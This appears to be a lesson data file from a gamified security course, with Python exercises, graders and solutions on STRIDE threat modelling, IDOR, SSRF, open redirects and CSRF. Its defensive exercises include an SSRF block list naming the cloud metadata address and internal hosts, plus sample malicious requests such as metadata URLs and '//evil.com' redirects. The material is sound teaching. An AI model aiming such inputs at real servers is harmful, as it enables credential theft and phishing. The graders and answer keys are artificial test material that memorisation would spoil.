      { title: "OWASP — Cryptographic Storage Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html" },
      { title: "OWASP — Threat Modeling", url: "https://owasp.org/www-community/Threat_Modeling" },
    ],
    story: `<b>T</b>ampering and <b>I</b>nformation disclosure are both countered by encryption (integrity + confidentiality in transit/at rest).`,
    concept: `A component with <code>encrypted=False</code> is exposed to tampering and eavesdropping.`,
    task: `Build <code>unencrypted</code> — names of components where <code>encrypted</code> is False (expect <code>['legacy-admin']</code>).`,
    starter: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\n# unencrypted = components without encryption\n`,
    check: `
if 'unencrypted' not in globals():
    _feedback = "Create unencrypted."
elif sorted(unencrypted) == ["legacy-admin"]:
    _passed = True; _feedback = "Tampering/disclosure exposure mapped — encrypt in transit and at rest. 🔏"
else:
    _feedback = f"Expected ['legacy-admin'], got {unencrypted}."
`,
    hints: ["Filter not c['encrypted'].", "Collect components whose encrypted flag is false."],
    solution: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\nunencrypted = [c["name"] for c in components if not c["encrypted"]]\nprint(unencrypted)`,
  },
  {
    id: "l89", world: "w18", title: "Elevation via Injection", xp: 130,
    deepDive: `STRIDE's <b>E</b>levation of privilege often enters through unvalidated input — injection (SQLi, command, template) that tricks the system into running attacker intent with higher rights.
<pre>injectable = [c["name"] for c in components if not c["validates_input"]]</pre>
<p>Counter it with <b>input validation</b> (allowlist), <b>parameterized</b> queries/commands, least-privilege execution, and output encoding.</p>`,
    examples: [
      `<b>Flag unvalidated:</b> components that don't validate input are injection-prone.`,
      `<b>Controls:</b> parameterized SQL, no shell string-building, allowlist validation, drop privileges.`,
    ],
    pitfalls: [
      `Validation ≠ parameterization — even validated input belongs in parameterized queries, not string concatenation.`,
      `Blocklist "sanitizing" misses encodings/variants; allowlist the valid shape.`,
      `Elevation can also come from authorization flaws (missing checks), not only injection.`,
    ],
    why: `Injection remains an OWASP Top 10 mainstay, and "how does injection lead to privilege escalation?" is a strong design question. Parameterize + validate + least privilege is the answer.`,
    keyPoints: [
      "Elevation often enters via injection from unvalidated input.",
      "Parameterize queries/commands; allowlist-validate input.",
      "Run with least privilege so a breach gains little.",
    ],
    references: [
      { title: "OWASP — Injection", url: "https://owasp.org/Top10/A03_2021-Injection/" },
      { title: "OWASP — Input Validation Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html" },
      { title: "OWASP — Threat Modeling", url: "https://owasp.org/www-community/Threat_Modeling" },
    ],
    story: `<b>E</b>levation of privilege often rides in through unvalidated input (injection). Flag components that don't validate input.`,
    concept: `Missing input validation (<code>validates_input=False</code>) opens injection → potential privilege escalation.`,
    task: `Build <code>injectable</code> — names of components where <code>validates_input</code> is False (expect <code>['legacy-admin', 'payment-svc']</code>).`,
    starter: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\n# injectable = components not validating input\n`,
    check: `
if 'injectable' not in globals():
    _feedback = "Create injectable."
elif sorted(injectable) == ["legacy-admin", "payment-svc"]:
    _passed = True; _feedback = "Injection surface mapped — validate and sanitize all input. 💉"
else:
    _feedback = f"Expected ['legacy-admin','payment-svc'], got {injectable}."
`,
    hints: ["Filter not c['validates_input'].", "Collect components that do not validate their input."],
    solution: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\ninjectable = [c["name"] for c in components if not c["validates_input"]]\nprint(injectable)`,
  },
  {
    id: "l90", world: "w18", title: "Repudiation Gaps", xp: 120,
    deepDive: `STRIDE's <b>R</b>epudiation = a user can deny an action because there's no reliable record. The control is <b>logging and audit</b> (tamper-evident, attributable):
<pre>no_logging = [c["name"] for c in components if not c["logs"]]</pre>
<p>(The sixth letter, <b>D</b>enial of service, is countered by availability controls — rate limits, quotas, autoscaling, redundancy.)</p>`,
    examples: [
      `<b>Flag silent components:</b> no logging = no accountability or forensic trail.`,
      `<b>Controls:</b> centralized, append-only/immutable logs with identity, timestamps, and integrity protection.`,
    ],
    pitfalls: [
      `Logs that the actor can edit/delete don't prevent repudiation — make them tamper-evident and off-box.`,
      `Logging sensitive data (passwords, tokens, PII) creates a new disclosure risk — log events, not secrets.`,
      `No time sync (UTC/NTP) undermines the evidentiary value of logs.`,
    ],
    why: `Repudiation/audit and the availability (DoS) leg round out STRIDE. Non-repudiation via tamper-evident logs is also a compliance requirement (audit trails).`,
    keyPoints: [
      "Repudiation ↔ logging/audit (attributable, tamper-evident).",
      "Keep logs off-box and immutable; sync clocks (UTC).",
      "DoS ↔ availability controls (rate limits, redundancy).",
    ],
    references: [
      { title: "OWASP — Logging Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" },
      { title: "OWASP — Security Logging & Monitoring Failures", url: "https://owasp.org/Top10/A09_2021-Security_Logging_and_Monitoring_Failures/" },
      { title: "OWASP — Threat Modeling", url: "https://owasp.org/www-community/Threat_Modeling" },
    ],
    story: `<b>R</b>epudiation — "I didn't do it" — is countered by logging/audit. Find components that don't log.`,
    concept: `No logging (<code>logs=False</code>) means no accountability or forensic trail.`,
    task: `Build <code>no_logging</code> — names of components where <code>logs</code> is False (expect <code>['legacy-admin']</code>).`,
    starter: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\n# no_logging = components without logging\n`,
    check: `
if 'no_logging' not in globals():
    _feedback = "Create no_logging."
elif sorted(no_logging) == ["legacy-admin"]:
    _passed = True; _feedback = "Repudiation gap mapped — log security-relevant actions. 📜"
else:
    _feedback = f"Expected ['legacy-admin'], got {no_logging}."
`,
    hints: ["Filter not c['logs'].", "Collect components that do not log — those leave repudiation gaps."],
    solution: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\nno_logging = [c["name"] for c in components if not c["logs"]]\nprint(no_logging)`,
  },
  {
    id: "l91", world: "w18", title: "BOSS: STRIDE Threat Model", xp: 300,
    deepDive: `The capstone produces a full STRIDE model: per-threat exposure lists plus a per-component <b>risk score</b> (how many controls it's missing).
<pre>def threat_model(components):
    return {
        "spoofing":   [... not authenticated ...],
        "tampering":  [... not encrypted ...],
        "injection":  [... not validating input ...],
        "repudiation":[... not logging ...],
        "risk": {c["name"]: [c["authenticated"], c["encrypted"],
                 c["validates_input"], c["logs"]].count(False)
                 for c in components},
    }</pre>
<p>Counting missing controls turns qualitative threats into a ranked remediation list — model, then prioritize.</p>`,
    examples: [
      `<b>Risk score:</b> a component missing all four controls scores 4 (fix first); a fully-controlled one scores 0.`,
      `<b>Prioritize:</b> sort components by score to decide remediation order.`,
    ],
    pitfalls: [
      `Equal weighting is a simplification — in reality weight by data sensitivity and exposure, not just a raw count.`,
      `A threat model is living — re-run it when the design changes, not once at the start.`,
      `Modeling without follow-through (tracked fixes) is theater; tie findings to work items.`,
    ],
    why: `"Threat model this design" is a senior interview/design-review staple. A STRIDE pass that yields a prioritized, scored remediation list (not just a list of fears) is exactly the deliverable.`,
    keyPoints: [
      "Map each component to the STRIDE threats it's exposed to.",
      "Score by missing controls to prioritize remediation.",
      "Keep the model living; weight by sensitivity in reality.",
    ],
    references: [
      { title: "Microsoft — Threat Modeling Tool & STRIDE", url: "https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool" },
      { title: "OWASP — Threat Modeling Process", url: "https://owasp.org/www-community/Threat_Modeling_Process" },
      { title: "OWASP — Threat Modeling", url: "https://owasp.org/www-community/Threat_Modeling" },
    ],
    story: `🏆 The grand finale. Produce a full STRIDE threat model: for each threat class, list the exposed components, and give each component a risk score (number of controls it's missing).`,
    concept: `Map every STRIDE-relevant gap and score risk:
<pre>def threat_model(components):
    return {
        "spoofing":   sorted(c["name"] for c in components if not c["authenticated"]),
        "tampering":  sorted(c["name"] for c in components if not c["encrypted"]),
        "injection":  sorted(c["name"] for c in components if not c["validates_input"]),
        "repudiation":sorted(c["name"] for c in components if not c["logs"]),
        "risk": {c["name"]: [c["authenticated"], c["encrypted"],
                 c["validates_input"], c["logs"]].count(False)
                 for c in components},
    }</pre>`,
    task: `Write <code>threat_model(components)</code> returning the four threat lists (sorted) plus a <code>risk</code> dict of name → count of missing controls. Call it into <code>model</code>.`,
    starter: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\n# define threat_model(components); then model = threat_model(components)\n`,
    check: `
if 'threat_model' not in globals() or not callable(threat_model):
    _feedback = "Define threat_model(components)."
else:
    _m = globals().get("model")
    _ok = (isinstance(_m, dict)
           and sorted(_m.get("spoofing", [])) == ["legacy-admin", "public-cdn"]
           and sorted(_m.get("tampering", [])) == ["legacy-admin"]
           and sorted(_m.get("injection", [])) == ["legacy-admin", "payment-svc"]
           and sorted(_m.get("repudiation", [])) == ["legacy-admin"]
           and isinstance(_m.get("risk"), dict)
           and _m["risk"].get("legacy-admin") == 4
           and _m["risk"].get("login-api") == 0
           and _m["risk"].get("payment-svc") == 1
           and _m["risk"].get("public-cdn") == 1)
    if _ok:
        _passed = True; _feedback = "🏆 FINAL BOSS DEFEATED. A complete STRIDE threat model with risk scoring. You've mastered secure design — go ace that interview. 🎓"
    else:
        _feedback = f"Need the four STRIDE lists + a risk dict (missing-control counts: legacy-admin=4, payment-svc=1, public-cdn=1, login-api=0). Got {_m}."
`,
    hints: [
      "Reuse your four filters for the threat lists.",
      "Risk = count of False among [authenticated, encrypted, validates_input, logs].",
      'Return a dict with spoofing/tampering/injection/repudiation + a risk sub-dict.',
    ],
    solution: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\ndef threat_model(components):\n    return {\n        "spoofing": sorted(c["name"] for c in components if not c["authenticated"]),\n        "tampering": sorted(c["name"] for c in components if not c["encrypted"]),\n        "injection": sorted(c["name"] for c in components if not c["validates_input"]),\n        "repudiation": sorted(c["name"] for c in components if not c["logs"]),\n        "risk": {c["name"]: [c["authenticated"], c["encrypted"], c["validates_input"], c["logs"]].count(False) for c in components},\n    }\n\nmodel = threat_model(components)\nprint(model)`,
  },

  /* ================= WORLD 19: WEB EXPLOITATION ================= */
  {
    id: "l92", world: "w19", title: "Catch IDOR", xp: 130,
    deepDive: `<b>IDOR</b> (Insecure Direct Object Reference) / BOLA is the web's #1 access-control bug: the app trusts a user-supplied object id without checking the requester <i>owns</i> it. Detect/deny by comparing requester to owner:
<pre>idor = [r["path"] for r in requests if r["user"] != r["owner"]]
# fix: server-side check — reject if request.user != resource.owner</pre>
<p>Changing <code>/orders/123</code> to <code>/orders/124</code> leaks another user's data when the ownership check is missing.</p>`,
    examples: [
      `<b>Flag cross-owner access:</b> requests where <code>user != owner</code> are IDOR.`,
      `<b>Fix:</b> enforce <code>if resource.owner != current_user: deny()</code> on every object fetch.`,
    ],
    pitfalls: [
      `Unguessable IDs (UUIDs) are <b>not</b> access control — still check ownership server-side.`,
      `Checking at the list endpoint but not the detail/update/delete endpoints leaves gaps.`,
      `Client-side hiding of IDs does nothing; the check must be server-side.`,
    ],
    why: `BOLA/IDOR tops the OWASP API Top 10 and appears constantly in real breaches and interviews. "Per-object server-side authorization" is the answer.`,
    keyPoints: [
      "IDOR = missing per-object ownership check.",
      "Enforce authorization server-side on every object operation.",
      "Random IDs are not a substitute for an access check.",
    ],
    references: [
      { title: "OWASP API1 — Broken Object Level Authorization", url: "https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/" },
      { title: "OWASP — Access Control Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    story: `🕷️ The web-exploit labs. First: IDOR (Insecure Direct Object Reference) — the server returns an object without checking you own it. Detect it in the request log.`,
    concept: `Each request names the requesting <code>user</code> and the resource's <code>owner</code>. If they differ and it's allowed, that's IDOR.`,
    task: `Build <code>idor</code> — the <code>path</code>s where <code>user</code> ≠ <code>owner</code> (expect <code>['/orders/2', '/orders/4']</code>).`,
    starter: `requests = [\n    {"user": "u1", "owner": "u1", "path": "/orders/1"},\n    {"user": "u1", "owner": "u2", "path": "/orders/2"},\n    {"user": "u3", "owner": "u3", "path": "/orders/9"},\n    {"user": "u3", "owner": "u1", "path": "/orders/4"},\n]\n\n# idor = paths where requester != owner\n`,
    check: `
if 'idor' not in globals():
    _feedback = "Create idor."
elif sorted(idor) == ["/orders/2", "/orders/4"]:
    _passed = True; _feedback = "IDOR caught — always verify object ownership, not just login. 🕷️"
else:
    _feedback = f"Expected ['/orders/2','/orders/4'], got {idor}."
`,
    hints: ["Compare r['user'] != r['owner'].", "Keep the path of every request where the acting user differs from the resource owner."],
    solution: `requests = [\n    {"user": "u1", "owner": "u1", "path": "/orders/1"},\n    {"user": "u1", "owner": "u2", "path": "/orders/2"},\n    {"user": "u3", "owner": "u3", "path": "/orders/9"},\n    {"user": "u3", "owner": "u1", "path": "/orders/4"},\n]\n\nidor = [r["path"] for r in requests if r["user"] != r["owner"]]\nprint(idor)`,
  },
  {
    id: "l93", world: "w19", title: "Block SSRF", xp: 140,
    deepDive: `<b>SSRF</b> (Server-Side Request Forgery) tricks your server into fetching an attacker-chosen URL — most dangerously internal targets like cloud metadata (<code>169.254.169.254</code>), localhost, or private ranges. Validate before fetching:
<pre>def is_safe_url(url):
    low = url.lower()
    blocked = ["169.254.169.254","localhost","127.0.0.1",
               "://10.","://192.168.","://172.16."]
    if any(b in low for b in blocked): return False
    return low.startswith("http://") or low.startswith("https://")</pre>`,
    examples: [
      `<b>Block metadata/internal:</b> reject the cloud metadata IP, localhost, and RFC1918 ranges.`,
      `<b>Allow public:</b> a normal <code>https://api.example.com</code> passes.`,
    ],
    pitfalls: [
      `<b>DNS rebinding / redirects:</b> a hostname can resolve to an internal IP, or a 302 can redirect to one — validate the <i>resolved IP</i> and disable redirects.`,
      `Blocklists miss encodings (decimal/hex IPs, IPv6, <code>0.0.0.0</code>) — prefer an allowlist of destinations.`,
      `Enforce <b>IMDSv2</b> and block egress to the metadata IP as defense-in-depth.`,
    ],
    why: `SSRF is a top cloud-era vuln (it fueled major breaches via metadata credential theft). Knowing DNS-rebinding and "validate the resolved IP + IMDSv2" shows real depth.`,
    keyPoints: [
      "SSRF = server fetches attacker URL; internal targets are worst.",
      "Allowlist destinations; validate the resolved IP; no redirects.",
      "Defense-in-depth: IMDSv2 + block metadata egress.",
    ],
    references: [
      { title: "OWASP — Server-Side Request Forgery", url: "https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/" },
      { title: "OWASP — SSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    story: `SSRF tricks your server into requesting internal URLs (cloud metadata, localhost, private ranges). Write the URL allow-check.`,
    concept: `Reject internal/metadata targets; allow normal public http(s):
<pre>blocked = ["169.254.169.254", "localhost", "127.0.0.1",
           "://10.", "://192.168.", "://172.16."]</pre>`,
    task: `Write <code>is_safe_url(url)</code> returning False for any URL hitting those internal targets, True for normal public http(s) URLs.`,
    starter: `# define is_safe_url(url)\n`,
    check: `
if 'is_safe_url' not in globals() or not callable(is_safe_url):
    _feedback = "Define is_safe_url(url)."
else:
    _a = is_safe_url("https://api.example.com")
    _b = is_safe_url("http://169.254.169.254/latest/meta-data/")
    _c = is_safe_url("http://localhost:8080")
    _d = is_safe_url("http://10.0.0.5/admin")
    if _a is True and _b is False and _c is False and _d is False:
        _passed = True; _feedback = "SSRF guard working — this is exactly how you stop metadata theft. 🛡️"
    else:
        _feedback = f"Public URL should be True; metadata/localhost/private should be False. Got {_a}/{_b}/{_c}/{_d}."
`,
    hints: ["Lowercase the url, check if any blocked substring is in it -> False.", "Otherwise return True if it starts with http:// or https://.", 'Keep a list of dangerous host/network substrings and reject the URL when any of them appears in it.'],
    solution: `def is_safe_url(url):\n    low = url.lower()\n    blocked = ["169.254.169.254", "localhost", "127.0.0.1", "://10.", "://192.168.", "://172.16."]\n    if any(b in low for b in blocked):\n        return False\n    return low.startswith("http://") or low.startswith("https://")\n\nprint(is_safe_url("http://169.254.169.254/latest/meta-data/"))`,
  },
  {
    id: "l94", world: "w19", title: "Stop Open Redirects", xp: 120,
    deepDive: `An <b>open redirect</b> lets a trusted link bounce users to an attacker site (<code>/login?next=https://evil.com</code>) — great for phishing and sometimes OAuth token theft. Only allow same-site relative paths:
<pre>def safe_redirect(target):
    return target.startswith("/") and not target.startswith("//")</pre>
<p><code>//evil.com</code> is <b>protocol-relative</b> (goes off-site) and an absolute <code>https://evil.com</code> is off-site — both must be rejected.</p>`,
    examples: [
      `<b>Allow:</b> <code>/dashboard</code>. <b>Reject:</b> <code>//evil.com</code>, <code>https://evil.com</code>.`,
      `<b>Allowlist approach:</b> map a short code to an approved destination instead of taking a raw URL.`,
    ],
    pitfalls: [
      `Forgetting the <code>//</code> (protocol-relative) case — <code>startswith("/")</code> alone lets <code>//evil.com</code> through.`,
      `Backslash and encoded tricks (<code>/\\evil.com</code>, <code>%2F%2F</code>) bypass naive checks — normalize first or allowlist.`,
      `Open redirects also weaken OAuth <code>redirect_uri</code> — validate those strictly.`,
    ],
    why: `Open redirect is a common phishing enabler and an OAuth pitfall. "Only same-site relative paths or an allowlist" is the expected fix.`,
    keyPoints: [
      "Only allow relative same-site paths (reject // and absolute URLs).",
      "Watch backslash/encoding bypasses; normalize or allowlist.",
      "Validate OAuth redirect_uri strictly too.",
    ],
    references: [
      { title: "OWASP — Unvalidated Redirects & Forwards Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html" },
      { title: "CWE-601 — Open Redirect", url: "https://cwe.mitre.org/data/definitions/601.html" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    story: `Open redirects send users to attacker sites via a trusted link. Only allow same-site relative paths.`,
    concept: `A safe redirect target is a relative path starting with a single <code>/</code> — not <code>//evil.com</code> (protocol-relative) and not an absolute <code>http(s)://</code> URL.`,
    task: `Write <code>safe_redirect(target)</code>: True only for a path starting with <code>/</code> but not <code>//</code>.`,
    starter: `# define safe_redirect(target)\n`,
    check: `
if 'safe_redirect' not in globals() or not callable(safe_redirect):
    _feedback = "Define safe_redirect(target)."
else:
    _a = safe_redirect("/dashboard")
    _b = safe_redirect("//evil.com")
    _c = safe_redirect("https://evil.com")
    if _a is True and _b is False and _c is False:
        _passed = True; _feedback = "Only same-site redirects allowed — open-redirect closed. 🔗"
    else:
        _feedback = f"'/dashboard' True; '//evil.com' and 'https://evil.com' False. Got {_a}/{_b}/{_c}."
`,
    hints: ["Must start with '/'.", "Must NOT start with '//'.", "A safe redirect target starts with a single slash but not a double slash — require both conditions."],
    solution: `def safe_redirect(target):\n    return target.startswith("/") and not target.startswith("//")\n\nprint(safe_redirect("//evil.com"))`,
  },
  {
    id: "l95", world: "w19", title: "Verify the CSRF Token", xp: 120,
    deepDive: `<b>CSRF</b> abuses a victim's existing session: a malicious page makes their browser submit a state-changing request. The defense is a secret the attacker can't know — an anti-CSRF token tied to the session:
<pre>def csrf_ok(session_token, form_token):
    return bool(form_token) and form_token == session_token</pre>
<p>Modern apps also set <code>SameSite</code> cookies (Lax/Strict) so the session cookie isn't sent on cross-site requests — defense in depth.</p>`,
    examples: [
      `<b>Reject mismatches/empties:</b> only a present, matching token passes.`,
      `<b>Layered defense:</b> anti-CSRF token + SameSite cookies + checking Origin/Referer.`,
    ],
    pitfalls: [
      `Comparing tokens non-constant-time can leak via timing — use a constant-time compare (<code>hmac.compare_digest</code>) in real code.`,
      `Putting the token in a cookie the JS reads (then echoing it) can be defeated by XSS — bind it to the server session.`,
      `GET requests shouldn't change state; CSRF protection assumes state changes are POST/PUT/DELETE.`,
    ],
    why: `CSRF is a classic web vuln; "token + SameSite" is the expected fix. Mentioning constant-time comparison and "state changes aren't GET" signals depth.`,
    keyPoints: [
      "Require a present, matching, session-bound anti-CSRF token.",
      "Add SameSite cookies; check Origin/Referer.",
      "Use constant-time compare; keep state changes off GET.",
    ],
    references: [
      { title: "OWASP — CSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" },
      { title: "Python docs — hmac.compare_digest", url: "https://docs.python.org/3/library/hmac.html#hmac.compare_digest" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    story: `CSRF forces a logged-in user's browser to submit a forged request. The defense: a secret token the attacker can't know.`,
    concept: `The submitted form token must be present AND match the session token:
<pre>return bool(form_token) and form_token == session_token</pre>`,
    task: `Write <code>csrf_ok(session_token, form_token)</code> returning True only when the form token is non-empty and equals the session token.`,
    starter: `# define csrf_ok(session_token, form_token)\n`,
    check: `
if 'csrf_ok' not in globals() or not callable(csrf_ok):
    _feedback = "Define csrf_ok(session_token, form_token)."
else:
    _a = csrf_ok("abc123", "abc123")
    _b = csrf_ok("abc123", "")
    _c = csrf_ok("abc123", "wrong")
    if _a is True and _b is False and _c is False:
        _passed = True; _feedback = "CSRF token validated — forged cross-site requests rejected. 🎫"
    else:
        _feedback = f"Match=True, empty=False, mismatch=False. Got {_a}/{_b}/{_c}."
`,
    hints: ["Reject empty tokens.", "Require exact match.", "Reject empty tokens and require the form token to exactly match the session token."],
    solution: `def csrf_ok(session_token, form_token):\n    return bool(form_token) and form_token == session_token\n\nprint(csrf_ok("abc123", "wrong"))`,
  },
  {
    id: "l96", world: "w19", title: "BOSS: Request Firewall", xp: 280,
    deepDive: `The capstone composes every web defense into one gate that returns a verdict <i>and</i> the reasons — like an application-layer firewall / middleware:
<pre>def gate(req):
    reasons = []
    if req["user"] != req["owner"]: reasons.append("idor")
    if not is_safe_url(req["url"]): reasons.append("ssrf")
    if not (req["redirect"].startswith("/") and not req["redirect"].startswith("//")):
        reasons.append("redirect")
    if not (req["csrf_form"] and req["csrf_form"] == req["csrf_session"]):
        reasons.append("csrf")
    return {"allowed": not reasons, "reasons": sorted(reasons)}</pre>`,
    examples: [
      `<b>Explainable block:</b> a malicious request returns <code>allowed: False</code> with every reason it failed.`,
      `<b>Middleware pattern:</b> run such checks centrally (one place) rather than scattered per-handler.`,
    ],
    pitfalls: [
      `A central gate is good, but it must not replace per-handler authorization (object-level checks still belong near the data).`,
      `Returning only "blocked" without reasons makes debugging and tuning impossible — emit structured reasons.`,
      `Defense-in-depth: a WAF/gate complements, not replaces, secure coding in each component.`,
    ],
    why: `Composing IDOR/SSRF/redirect/CSRF checks into explainable middleware shows you think in layered, centralized defenses — exactly the senior application-security mindset.`,
    keyPoints: [
      "Centralize common checks into explainable middleware.",
      "Return a verdict + structured reasons for tuning/debugging.",
      "Gate complements (doesn't replace) per-handler authorization.",
    ],
    references: [
      { title: "OWASP — Application Security Verification Standard (ASVS)", url: "https://owasp.org/www-project-application-security-verification-standard/" },
      { title: "OWASP Top 10 (2021)", url: "https://owasp.org/Top10/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    story: `🏆 Combine every web defense into one request gate that returns a verdict and the exact reasons it blocked — an application-layer guard.`,
    concept: `Check all four classes and collect reasons:
<pre>def gate(req):
    reasons = []
    if req["user"] != req["owner"]: reasons.append("idor")
    if not is_safe_url(req["url"]): reasons.append("ssrf")
    if not (req["redirect"].startswith("/") and not req["redirect"].startswith("//")):
        reasons.append("redirect")
    if not (req["csrf_form"] and req["csrf_form"] == req["csrf_session"]):
        reasons.append("csrf")
    return {"allowed": not reasons, "reasons": sorted(reasons)}</pre>`,
    task: `Write <code>gate(req)</code> returning <code>{"allowed": bool, "reasons": sorted}</code>. Call it on the malicious <code>req</code> into <code>result</code>.`,
    starter: `def is_safe_url(url):\n    low = url.lower()\n    blocked = ["169.254.169.254", "localhost", "127.0.0.1", "://10.", "://192.168.", "://172.16."]\n    if any(b in low for b in blocked):\n        return False\n    return low.startswith("http://") or low.startswith("https://")\n\nreq = {"user": "u1", "owner": "u2", "url": "http://169.254.169.254/latest", "redirect": "//evil.com", "csrf_session": "abc", "csrf_form": "xyz"}\n\n# define gate(req); then result = gate(req)\n`,
    check: `
if 'gate' not in globals() or not callable(gate):
    _feedback = "Define gate(req)."
else:
    _r = globals().get("result")
    if isinstance(_r, dict) and _r.get("allowed") is False and sorted(_r.get("reasons", [])) == ["csrf", "idor", "redirect", "ssrf"]:
        _passed = True; _feedback = "🏆 BOSS DEFEATED. A multi-check application firewall catching IDOR, SSRF, open-redirect and CSRF at once. You're interview-ready."
    else:
        _feedback = f"Malicious req should be blocked with all four reasons. Got {_r}."
`,
    hints: [
      "Append a reason string for each failing check.",
      "Reuse is_safe_url for the SSRF check.",
      'The request is allowed only when no reasons were collected — return that flag alongside the sorted reasons.',
    ],
    solution: `def is_safe_url(url):\n    low = url.lower()\n    blocked = ["169.254.169.254", "localhost", "127.0.0.1", "://10.", "://192.168.", "://172.16."]\n    if any(b in low for b in blocked):\n        return False\n    return low.startswith("http://") or low.startswith("https://")\n\nreq = {"user": "u1", "owner": "u2", "url": "http://169.254.169.254/latest", "redirect": "//evil.com", "csrf_session": "abc", "csrf_form": "xyz"}\n\ndef gate(req):\n    reasons = []\n    if req["user"] != req["owner"]:\n        reasons.append("idor")\n    if not is_safe_url(req["url"]):\n        reasons.append("ssrf")\n    if not (req["redirect"].startswith("/") and not req["redirect"].startswith("//")):\n        reasons.append("redirect")\n    if not (req["csrf_form"] and req["csrf_form"] == req["csrf_session"]):\n        reasons.append("csrf")\n    return {"allowed": not reasons, "reasons": sorted(reasons)}\n\nresult = gate(req)\nprint(result)`,
  },

  /* ================= WORLD 20: COMPLIANCE & GOVERNANCE ================= */
  {
    id: "l97", world: "w20", title: "Detect PII", xp: 130,
    deepDive: `Privacy compliance (GDPR, CCPA, PCI) starts with <b>knowing where personal data is</b>. A PII scanner greps content for patterns like emails and SSNs:
<pre>import re
re.search(r"\\w+@\\w+\\.\\w+|\\d{3}-\\d{2}-\\d{4}", text)</pre>
<p>Classification feeds everything else — retention, access rules, encryption, and data-subject requests all depend on knowing what's sensitive and where it lives.</p>`,
    examples: [
      `<b>Flag records with PII:</b> keep lines matching an email or SSN pattern.`,
      `<b>Real tooling:</b> Microsoft Purview, AWS Macie, and DLP tools do pattern + ML classification at scale.`,
    ],
    pitfalls: [
      `Regex alone over/under-matches (valid emails are complex; SSNs have rules) — combine patterns with context/validation.`,
      `PII is broader than email/SSN — names, phone, IP, device IDs, location can all be personal data under GDPR.`,
      `Scanning content but not metadata/filenames/backups misses copies.`,
    ],
    why: `"How would you find PII across the estate?" is a core privacy/compliance question. Pattern + context classification feeding retention/access is the mature answer.`,
    keyPoints: [
      "Compliance starts with data discovery/classification.",
      "PII is broader than email/SSN (names, IPs, device IDs...).",
      "Classification drives retention, access, encryption, DSARs.",
    ],
